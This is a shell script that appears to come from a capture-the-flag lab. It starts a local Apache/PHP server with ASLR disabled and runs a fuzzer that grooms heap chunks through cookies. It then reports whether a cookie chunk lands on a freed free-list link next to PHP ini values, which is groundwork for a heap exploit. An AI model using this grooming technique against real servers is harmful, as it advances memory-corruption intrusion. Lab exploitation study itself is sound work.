#!/bin/sh
# Cookie-chunk placement probe for 26 (Den gode gamle web server).
#
# The single freed link only helps when a cookie chunk and an ini value string sit in the same
# free list. heap.php's w=1 mode reports the chunk address the cookie string actually got, so
# this harness runs one producer/consumer exchange and prints three facts together: the value
# band (from the n= ruler probe), the whole free-lists array (arr=), and the cookie's own chunk
# address (chunk=). Overlap between the chunk list and the value band is the target.
#
# usage: [PORT=8371] [RULER=56] [CKLEN=16] [GROOM=26] [A=7ffff7002000] [ALEN=16384] sh tmp/lab/ckpos.sh
set -u
cd . || exit 1
LAB=tmp/lab
PFX=$PWD/tmp/httpd-lab
BIN=$PFX/bin/httpd
PORT="${PORT:-8371}"
RULER="${RULER:-56}"
CKLEN="${CKLEN:-16}"
GROOM="${GROOM:-26}"
SIZE="${SIZE:-1048576}"
A="${A:-7ffff7000040}"
ALEN="${ALEN:-16384}"
NEEDLE="${NEEDLE:-CCCCCCCCCCCCCCCC,aaaaaaaaaaaaaa}"
PRE="${PRE:-0}"
POST="${POST:-0}"
MAX="${MAX:-200}"
CONF=$PWD/$LAB/ckpos.conf
OUT=$LAB/ckpos

cat > "$CONF" <<EOF
ServerRoot "$PFX"
Listen $PORT
PidFile $PWD/$LAB/ckpos.pid
ErrorLog $PWD/$LAB/ckpos-error.log
LoadModule unixd_module modules/mod_unixd.so
LoadModule authz_core_module modules/mod_authz_core.so
LoadModule authz_host_module modules/mod_authz_host.so
LoadModule dir_module modules/mod_dir.so
LoadModule mime_module modules/mod_mime.so
LoadModule alias_module modules/mod_alias.so
ServerName localhost
LoadModule php_module "$PWD/challenges/Den_gode_gamle_web_server/work/libphp.so"
TypesConfig conf/mime.types
AddType application/x-httpd-php .php
DocumentRoot "$PWD/$LAB/htdocs"
<Directory "$PWD/$LAB/htdocs">
    Options Indexes FollowSymLinks
    AllowOverride All
    Require all granted
</Directory>
DirectoryIndex index.php
LimitRequestBody 0
StartServers 1
MinSpareServers 0
MaxSpareServers 0
MaxRequestsPerChild 0
EOF

sh $LAB/setruler.sh "$RULER" >/dev/null 2>&1
env LD_LIBRARY_PATH=$PFX/lib setarch -R "$BIN" -d "$PFX" -f "$CONF" -k stop >/dev/null 2>&1
sleep 0.5
env LD_LIBRARY_PATH=$PFX/lib setarch -R "$BIN" -d "$PFX" -f "$CONF" -k start 2>/dev/null
sleep 1
rm -rf "$OUT"; mkdir -p "$OUT"
CK=$(tr -d '\n\r ' < "$LAB/ck-v5.hex")
env LD_LIBRARY_PATH=$PFX/lib ./bin/labfuzz -host "127.0.0.1:$PORT" -repeat 1 -timeout 20s \
    -mode mix -cmode get -size "$SIZE" -ckgroom "$GROOM" -cklen "$CKLEN" -ckurl -ckseq "$CK" \
    -path "/heap.php?n=$NEEDLE&a=$A&alen=$ALEN&pre=$PRE&post=$POST&max=$MAX" -cpath /leak.php -dump "$OUT" >/dev/null 2>&1
env LD_LIBRARY_PATH=$PFX/lib setarch -R "$BIN" -d "$PFX" -f "$CONF" -k graceful >/dev/null 2>&1
F=$(ls "$OUT"/001-*.html 2>/dev/null | head -1)
if [ -z "$F" ]; then echo "ruler=$RULER cklen=$CKLEN no response"; exit 0; fi
printf 'ruler=%s cklen=%s\n' "$RULER" "$CKLEN"
sed 's/<[^>]*>//g' "$F" | grep -E '^(HIT|MISS)' | awk '
    /^HIT/ { lbl = substr($2, 1, 4); addr = "";
             for (i = 3; i <= NF; i++) if ($i ~ /^addr=/) addr = substr($i, 6);
             if (!(lbl in first)) first[lbl] = addr;
             last[lbl] = addr; cnt[lbl]++; next }
    /^MISS/ { print "  miss " $2 }
    END { for (l in first) printf "  %s hits=%d first=%s last=%s\n", l, cnt[l], first[l], last[l] }'
exit 0
